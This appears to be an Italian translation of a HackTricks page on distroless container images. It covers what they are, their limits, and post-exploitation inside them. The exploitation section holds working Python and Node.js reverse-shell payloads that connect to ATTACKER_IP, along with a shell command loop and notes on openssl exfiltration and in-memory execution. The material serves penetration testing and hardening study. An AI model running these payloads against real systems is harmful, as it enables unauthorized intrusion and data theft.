# <span class="translation-source-anchor" id="kontainer-distroless"></span><span class="translation-source-anchor" id="distroless-containers"></span>Container distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ringkasan"></span><span class="translation-source-anchor" id="overview"></span>Panoramica

Un’immagine container **distroless** include i **componenti runtime minimi necessari per eseguire una specifica applicazione**, rimuovendo intenzionalmente gli strumenti di distribuzione abituali, come gestori di pacchetti, shell e ampie raccolte di utilità generiche dello spazio utente. In pratica, le immagini distroless contengono spesso solo il binario o il runtime dell’applicazione, le librerie condivise, i bundle di certificati e una struttura del filesystem molto ridotta. <sup>[[1]](#references)</sup>

Il punto non è che distroless sia una nuova primitiva di isolamento del kernel. Distroless è una **strategia di progettazione delle immagini**. Cambia ciò che è disponibile **all’interno** del filesystem del container, non il modo in cui il kernel isola il container. Questa distinzione è importante, perché distroless rafforza l’ambiente principalmente riducendo ciò che un aggressore può usare dopo aver ottenuto l’esecuzione di codice. Non sostituisce namespace, seccomp, capabilities, AppArmor, SELinux o altri meccanismi di isolamento runtime.

## <span class="translation-source-anchor" id="alasan-distroless-digunakan"></span><span class="translation-source-anchor" id="why-distroless-exists"></span>Perché esiste Distroless

Le immagini distroless vengono usate principalmente per ridurre:

- le dimensioni dell’immagine
- la complessità operativa dell’immagine
- il numero di pacchetti e binari che potrebbero contenere vulnerabilità
- il numero di strumenti post-sfruttamento disponibili per impostazione predefinita a un aggressore

Ecco perché le immagini distroless sono popolari nelle distribuzioni di applicazioni in produzione. Un container che non contiene shell, gestori di pacchetti e quasi nessuno strumento generico è di solito più semplice da gestire operativamente e più difficile da sfruttare in modo interattivo dopo una compromissione.

Esempi di famiglie di immagini distroless note includono:

- le immagini distroless di Google <sup>[[1]](#references)</sup>
- le immagini minimali/rafforzate di Chainguard <sup>[[2]](#references)</sup>

Verifica il tag esatto dell’immagine per stabilire se un workload dispone di una shell. [Le immagini di debug Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), incluse le varianti `:debug` e `:debug-nonroot`, includono una shell BusyBox. Usa queste varianti per la risoluzione dei problemi e scegli la corrispondente immagine non-debug per i workload di produzione che devono essere eseguiti senza shell.

## <span class="translation-source-anchor" id="hal-yang-bukan-dimaksud-dengan-distroless"></span><span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Cosa non significa Distroless

Un container distroless **non è**:

- automaticamente senza privilegi di root
- automaticamente non privilegiato
- automaticamente in sola lettura
- automaticamente protetto da seccomp, AppArmor o SELinux
- automaticamente al sicuro dalle evasioni dei container

È comunque possibile eseguire un'immagine distroless con `--privileged`, condividendo gli spazi dei nomi dell'host, usando bind mount pericolosi o montando un socket del runtime. In questo scenario, l'immagine può essere minimale, ma il container può comunque essere gravemente insicuro. Distroless modifica la **superficie di attacco dello userland**, non il **confine di fiducia del kernel**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Caratteristiche operative tipiche

Quando si compromette un container distroless, la prima cosa che si nota di solito è che le supposizioni abituali non valgono più. Potrebbero non esserci `sh`, `bash`, `ls`, `id`, `cat` e, a volte, neppure un ambiente basato su libc che si comporti come previsto dalle consuete tecniche operative. Questo riguarda sia l'attacco sia la difesa, perché la mancanza di strumenti cambia il debugging, la risposta agli incidenti e le attività successive allo sfruttamento.

Gli schemi più comuni sono:

- è presente il runtime dell'applicazione, ma poco altro
- i payload basati su shell non funzionano perché non c'è una shell
- i comandi in una riga per l'enumerazione più comuni non funzionano perché mancano i binari ausiliari
- sono spesso presenti anche protezioni del file system, come un rootfs in sola lettura o `noexec` nelle posizioni tmpfs scrivibili

Questa combinazione è ciò che di solito porta a parlare di «weaponizzazione di distroless».

## <span class="translation-source-anchor" id="distroless-e-post-sfruttamento"></span><span class="translation-source-anchor" id="distroless-e-post-exploitation"></span><span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless e attività successive allo sfruttamento

La principale difficoltà offensiva in un ambiente distroless non è sempre l'RCE iniziale. Spesso è ciò che succede dopo. Se il workload compromesso consente l'esecuzione di codice in un runtime linguistico come Python, Node.js, Java o Go, potrebbe essere possibile eseguire logica arbitraria, ma non attraverso i normali flussi di lavoro incentrati sulla shell, comuni con altri target Linux.

Ciò significa che le attività successive allo sfruttamento si orientano spesso in una di tre direzioni:

1. **Usare direttamente il runtime linguistico esistente** per enumerare l'ambiente, aprire socket, leggere file o predisporre payload aggiuntivi.
2. **Caricare i propri strumenti in memoria** se il file system è in sola lettura o le posizioni scrivibili sono montate con `noexec`.
3. **Sfruttare i binari già presenti nell'immagine** se l'applicazione o le sue dipendenze includono qualcosa di inaspettatamente utile.

## <span class="translation-source-anchor" id="abuso"></span><span class="translation-source-anchor" id="abuse"></span>Sfruttare

### <span class="translation-source-anchor" id="արդեն-առկա-runtime-ի-թվարկում"></span><span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Enumerare il runtime già disponibile

In molti container distroless non c'è una shell, ma è comunque presente un runtime applicativo. Se il target è un servizio Python, Python è disponibile. Se il target è Node.js, Node è disponibile. Spesso questo offre funzionalità sufficienti per enumerare i file, leggere le variabili d'ambiente, aprire shell inverse e predisporre l'esecuzione in memoria senza mai invocare `/bin/sh`.

Un semplice esempio con Python:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Un semplice esempio con Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- recupero delle variabili d'ambiente, che spesso includono credenziali o endpoint di servizi
- enumerazione del file system senza `/bin/ls`
- individuazione dei percorsi scrivibili e dei segreti montati

### <span class="translation-source-anchor" id="ինտերակտիվ-աշխատանք-runtime-ով-առանց-binsh-ի"></span><span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Runtime interattivo senza `/bin/sh`

Se l'immagine non contiene `sh` né `bash`, una classica shell inversa basata su shell non funziona. In tal caso, esponi una sessione interattiva nel runtime del linguaggio installato invece di avviare una shell inesistente.

Ad esempio, questo payload Python reindirizza una console Python interattiva tramite un socket:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

L'approccio equivalente in Node.js può valutare JavaScript ricevuto tramite un socket. È una REPL JavaScript, non una shell del sistema operativo; le operazioni su file system, processi e rete devono essere eseguite tramite le API di Node:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Entrambi gli esempi richiedono connettività in uscita e un interprete disponibile, e offrono solo le funzionalità esposte da quell'interprete.

Se l'immagine include inaspettatamente `/bin/sh`, i classici payload di shell assistiti da interprete restano utili. Sono mostrati separatamente perché non sono davvero privi di shell:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Il vecchio schema di ciclo di comandi Python è utile anche quando `/bin/sh` è presente ma una PTY interattiva è scomoda. Lo manteniamo qui indicando esplicitamente la dipendenza effettiva: `subprocess.run(..., shell=True)` invoca la shell di sistema e quindi **non** è una tecnica senza shell.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="ամբողջական-օրինակ-python-ով-հրամանների-ցիկլ-առանց-shell-ի"></span><span class="translation-source-anchor" id="esempio-completo-loop-di-comandi-python-senza-shell"></span><span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Esempio completo: ciclo di comandi Python senza shell

Se l'immagine contiene Python ma non dispone affatto di una shell, una REPL Python locale può comunque consentire di esaminare file system, ambiente e rete:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Questo ciclo non invoca `/bin/sh`. Valuta direttamente espressioni e istruzioni Python, quindi le operazioni devono utilizzare le API Python anziché i comandi della shell. Entro questi limiti, può comunque offrire gran parte delle funzionalità di una shell di base: enumerazione del file system e dell'ambiente, accesso ai dati, attività di rete e predisposizione di altri payload tramite il runtime installato.

### <span class="translation-source-anchor" id="գործիքների-կատարում-հիշողության-մեջ"></span><span class="translation-source-anchor" id="in-memory-tool-execution"></span>Esecuzione di strumenti in memoria

Le immagini distroless sono spesso abbinate a:

- `readOnlyRootFilesystem: true`
- un tmpfs scrivibile ma `noexec`, come `/dev/shm`
- assenza di strumenti per la gestione dei pacchetti

Questa combinazione rende inaffidabili i classici flussi di lavoro «scarica il binario su disco ed eseguilo». In questi casi, le tecniche di esecuzione in memoria diventano la soluzione principale.

La pagina dedicata è:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Le tecniche più pertinenti sono:

- `memfd_create` + `execve` tramite runtime di scripting <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Per un servizio Python, Node.js o PHP, il punto di ingresso può essere un bug dell'applicazione, come un'iniezione di template, il prototype pollution o una valutazione non sicura. Se consente l'esecuzione di codice all'interno del processo, una tecnica basata su `/proc/self/mem` può eseguire un loader senza una shell o un file eseguibile su disco. L'esecuzione avviene comunque con l'identità del processo del container; per evadere dal container è necessaria una vulnerabilità distinta nel runtime o nel confine con l'host. Per i prerequisiti, consulta le [tecniche per sistemi di sola lettura/noexec/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md).

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Binari già presenti nell'immagine

Alcune immagini distroless contengono ancora binari necessari al funzionamento che possono tornare utili dopo una compromissione. Un esempio osservato di frequente è `openssl`, perché talvolta le applicazioni ne hanno bisogno per attività legate alla crittografia o a TLS.

Un modello di ricerca rapido è:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Se è presente `openssl`, potrebbe essere utilizzabile per:

- connessioni TLS in uscita
- esfiltrazione di dati tramite un canale di uscita consentito
- preparazione di dati di payload in blob codificati o cifrati

L'abuso preciso dipende da ciò che è effettivamente installato, ma l'idea generale è che distroless non significa «nessuno strumento»; significa «molti meno strumenti rispetto a un'immagine di distribuzione normale».

## <span class="translation-source-anchor" id="comprobaciones"></span><span class="translation-source-anchor" id="checks"></span>Verifiche

Lo scopo di queste verifiche è determinare se l'immagine sia davvero distroless nella pratica e quali runtime o binari di supporto siano ancora disponibili dopo lo sfruttamento.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Ecco cosa è interessante:

- Se non è presente una shell ma è disponibile un runtime come Python o Node, dopo lo sfruttamento occorre passare all'esecuzione tramite runtime.
- Se il filesystem radice è di sola lettura e `/dev/shm` è scrivibile ma `noexec`, le tecniche di esecuzione in memoria diventano molto più pertinenti.
- Se sono presenti binari di supporto come `openssl`, `busybox` o `java`, potrebbero offrire funzionalità sufficienti per ottenere ulteriore accesso.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Impostazioni predefinite del runtime

| Stile dell’immagine / piattaforma | Stato predefinito | Comportamento tipico | Indebolimenti manuali comuni |
| --- | --- | --- | --- |
| Immagini in stile Google Distroless | Userland minimale per progettazione | Nessuna shell, nessun gestore di pacchetti, solo dipendenze dell’applicazione/runtime | aggiunta di livelli di debug, shell sidecar, copia di busybox o di strumenti |
| Immagini minimali Chainguard | Userland minimale per progettazione | Superficie dei pacchetti ridotta, spesso incentrata su un singolo runtime o servizio | uso di `:latest-dev` o varianti di debug, copia di strumenti durante la build |
| Carichi di lavoro Kubernetes che usano immagini Distroless | Dipende dalla configurazione del Pod | Distroless riguarda solo lo userland; il livello di sicurezza del Pod dipende comunque dalla specifica del Pod e dalle impostazioni predefinite del runtime | aggiunta di container di debug effimeri, mount dell’host, impostazioni Pod privilegiate |
| Docker / Podman con immagini Distroless | Dipende dai flag di esecuzione | Sistema di file minimale, ma la sicurezza del runtime dipende comunque dai flag e dalla configurazione del demone | `--privileged`, condivisione degli spazi dei nomi dell’host, mount del socket del runtime, bind mount dell’host in scrittura |

Il punto fondamentale è che Distroless è una **proprietà dell’immagine**, non una protezione del runtime. Il suo valore deriva dalla riduzione di ciò che è disponibile all’interno del sistema di file dopo una compromissione. Le build multi-stage sono un metodo comune per escludere gli strumenti di compilazione dall’immagine finale. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Pagine correlate

Per le tecniche di elusione del filesystem e di esecuzione in memoria comunemente necessarie negli ambienti distroless:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Per gli abusi del runtime dei container, dei socket e dei mount che si applicano anche ai carichi di lavoro distroless:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [GoogleContainerTools - immagini container Distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Documentazione di Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - pagina del manuale Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
